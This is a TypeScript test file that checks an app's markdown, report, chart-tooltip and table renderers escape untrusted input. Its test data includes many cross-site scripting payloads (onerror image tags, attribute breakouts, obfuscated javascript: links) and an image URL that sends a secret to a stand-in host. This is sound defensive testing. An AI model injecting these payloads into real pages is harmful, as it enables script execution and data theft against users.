// @vitest-environment happy-dom
import { beforeEach, describe, expect, it, vi } from 'vitest';

// Why: the global marked stub would hide the real sanitizing behaviour.
vi.mock('marked', async () => await vi.importActual<typeof import('marked')>('marked'));

import { parseMarkdown } from './logic';
import { reportsRenderer } from './renderers/reports-renderer';
import { insightsRenderer } from './insightsRenderer';
import { renderArchive } from './renderer';
import { MessageCard } from './components/message-card';
import { I18N_DATA } from './locales';
import type { IReportData, Message, UserStats } from './types';

const IMG = '<img src=x onerror=alert(1)>';
const BREAKOUT = '"><img src=x onerror=alert(1)>';
const i18n = I18N_DATA.en;

function mount(html: string): HTMLElement {
    const el = document.createElement('div');
    el.innerHTML = html;
    return el;
}

function expectInert(root: ParentNode): void {
    expect(root.querySelector('img, script, iframe, object, embed, form, style, marquee')).toBeNull();
    for (const el of root.querySelectorAll('*')) {
        expect([...el.attributes].map(a => a.name).filter(n => n.startsWith('on'))).toEqual([]);
    }
    for (const a of root.querySelectorAll('a[href]')) {
        const protocol = new URL(a.getAttribute('href')!, 'https://app.invalid/').protocol;
        expect(['http:', 'https:', 'mailto:', 'tel:']).toContain(protocol);
    }
}

function report(extra: Partial<IReportData>): IReportData {
    return { id: 1, start_date: '2026-01-01', end_date: '2026-01-01', report_summary: '', ...extra } as IReportData;
}

function renderSummary(summary: string): HTMLElement {
    document.body.innerHTML = '<div id="reportSummaryContent"></div>';
    reportsRenderer.render(report({ report_summary: summary }), 'en', i18n);
    return document.getElementById('reportSummaryContent')!;
}

describe('markdown from untrusted text', () => {
    it.each([
        IMG,
        `text ${IMG} text`,
        '<script>alert(1)</script>',
        '<iframe src="https://evil.example"></iframe>',
        '<b onmouseover=alert(1)>bold</b>',
        '<pre>\n<img/src=x/onerror=alert(1)>\n</pre>',
        '<pre> <img src=x onerror=alert(1) ',
        `| a |\n|---|\n| ${IMG} |`,
        `> [!NOTE]\n> ${IMG}`,
        `# heading ${IMG}`,
    ])('renders raw HTML %j as inert text', input => {
        expectInert(mount(parseMarkdown(input)));
    });

    it.each([
        '[x](javascript:alert(1))',
        '[x](JaVaScRiPt:alert(1))',
        '[x](&#106;avascript:alert(1))',
        '[x](javascript&colon;alert(1))',
        '[x](  vbscript:alert(1))',
        '[x](data:text/html,<script>alert(1)</script>)',
        '<javascript:alert(1)>',
        '[r]: javascript:alert(1)\n\n[r]',
        '[x](https://ok.example "t\\" onmouseover=alert(1) x=\\"")',
    ])('neutralises the link %j', input => {
        expectInert(mount(parseMarkdown(input)));
    });

    it('never loads images, which would leak data without a click', () => {
        const el = mount(parseMarkdown('![chart](https://evil.example/?d=secret)'));
        expectInert(el);
        expect(el.textContent).toContain('chart');
    });

    it('keeps safe links and formatting', () => {
        const el = mount(parseMarkdown('**b** [a](https://ok.example/?q=1&amp;r=2) [h](#top) <mailto:a@b.co>'));
        expect([...el.querySelectorAll('a')].map(a => a.getAttribute('href')))
            .toEqual(['https://ok.example/?q=1&r=2', '#top', 'mailto:a@b.co']);
        expect(el.querySelector('strong')?.textContent).toBe('b');
    });
});

describe('report rendering', () => {
    it('sanitises the summary body', () => {
        const el = renderSummary(`## Title\n\n${IMG}\n\n[x](javascript:alert(1))`);
        expectInert(el);
        expect(el.querySelector('h2')?.textContent).toBe('Title');
    });

    it('escapes stalled-task JSON block fields', () => {
        const row = { source: IMG, requester: IMG, assignee: BREAKOUT, status: IMG, days: IMG, task: IMG };
        const el = renderSummary(`\`\`\`json\n${JSON.stringify([row])}\n\`\`\``);
        expect(el.querySelector('.c-report-table')).not.toBeNull();
        expectInert(el);
        expect(el.textContent).toContain(IMG);
    });

    it('escapes activity JSON block fields', () => {
        const row = { customer: IMG, count: IMG, summary: BREAKOUT };
        const el = renderSummary(`\`\`\`json\n${JSON.stringify([row])}\n\`\`\``);
        expect(el.querySelector('.c-report-table')).not.toBeNull();
        expectInert(el);
    });

    it('keeps replacement patterns in component data literal', () => {
        const el = renderSummary(`before\n\n\`\`\`json\n${JSON.stringify([{ task: "$' $& $`" }])}\n\`\`\`\n\nafter`);
        expect(el.querySelector('.c-report-table td:last-child')?.textContent).toBe("$' $& $`");
    });

    it('escapes report titles and dates in the history list', () => {
        const el = document.createElement('div');
        reportsRenderer.renderHistory(el, [report({ title: IMG, start_date: BREAKOUT })], () => {}, i18n);
        expectInert(el);
        expect(el.querySelector('.c-insights-report-item__custom-title')?.textContent).toBe(IMG);
    });

    it.each([
        ['reportMatrixChart', 'rect', 2],
        ['reportNetworkChart', 'line', IMG],
        ['reportNetworkChart', 'g', 2],
    ])('escapes names and weights in the %s %s tooltip', (chartId, target, weight) => {
        vi.stubGlobal('requestAnimationFrame', (cb: FrameRequestCallback) => { cb(0); return 0; });
        document.body.innerHTML = `<div id="${chartId}"></div>`;
        const visualization_data = JSON.stringify({
            nodes: [{ id: IMG, name: IMG, value: IMG }, { id: 'b', name: BREAKOUT }],
            links: [{ source: IMG, target: 'b', weight }],
        });
        reportsRenderer.render(report({ visualization_data }), 'en', i18n);
        document.querySelectorAll(`#${chartId} ${target}`).forEach(el => el.dispatchEvent(new MouseEvent('mousemove')));
        const tooltip = document.getElementById('report-tooltip')!;
        expect(tooltip.textContent).toContain(IMG);
        expectInert(tooltip);
    });
});

describe('insights and table sinks', () => {
    beforeEach(() => { document.body.innerHTML = ''; });

    it('escapes source names in the heatmap tooltip', () => {
        const cell = mount('<div></div>').firstElementChild as HTMLElement;
        cell.dataset.date = IMG;
        cell.dataset.count = IMG;
        cell.dataset.counts = JSON.stringify({ [IMG]: IMG });
        insightsRenderer.updateTooltip(cell, new MouseEvent('mousemove'));
        expectInert(document.getElementById('heatmap-tooltip')!);
    });

    it('escapes source names in the pie tooltip', () => {
        document.body.innerHTML = '<div id="source-distribution-slot"></div>';
        insightsRenderer.renderChannelDistribution(
            { source_distribution: { [IMG]: 1 }, source_distribution_total: {} } as unknown as UserStats, i18n);
        document.querySelector('#source-distribution-slot path')!.dispatchEvent(new MouseEvent('mousemove'));
        expectInert(document.getElementById('pie-tooltip')!);
    });

    it('escapes error messages and model names', () => {
        const el = document.createElement('div');
        insightsRenderer.renderError(el, IMG, i18n);
        expectInert(el);
        document.body.innerHTML = '<div id="ai-usage-consolidated"></div>';
        insightsRenderer.renderTokenUsage({ model: IMG } as never, i18n);
        expectInert(document.body);
    });

    it('does not trust the type of model-supplied exclusion metadata', () => {
        const metadata = { exclusion_candidate: { status: 'pending', days_stalled: IMG } };
        const card = mount(MessageCard({ id: 1, task: 't', done: false, metadata, lang: 'en' } as unknown as Parameters<typeof MessageCard>[0]));
        expectInert(card);
        expect(card.textContent).toContain('Idle for 31+ days');
    });

    it('escapes the source attribute in the archive table and message card', () => {
        const msg = { id: 1, task: IMG, requester: IMG, source: BREAKOUT, source_channels: [BREAKOUT], done: false } as Message;
        document.body.innerHTML = '<table><tbody id="archiveBody"></tbody></table>';
        renderArchive([{ ...msg, timestamp: BREAKOUT, completed_at: BREAKOUT }]);
        expectInert(document.body);
        expectInert(mount(MessageCard({ ...msg, lang: 'en', timestamp: BREAKOUT, updated_at: BREAKOUT + ' ' })));
    });
});
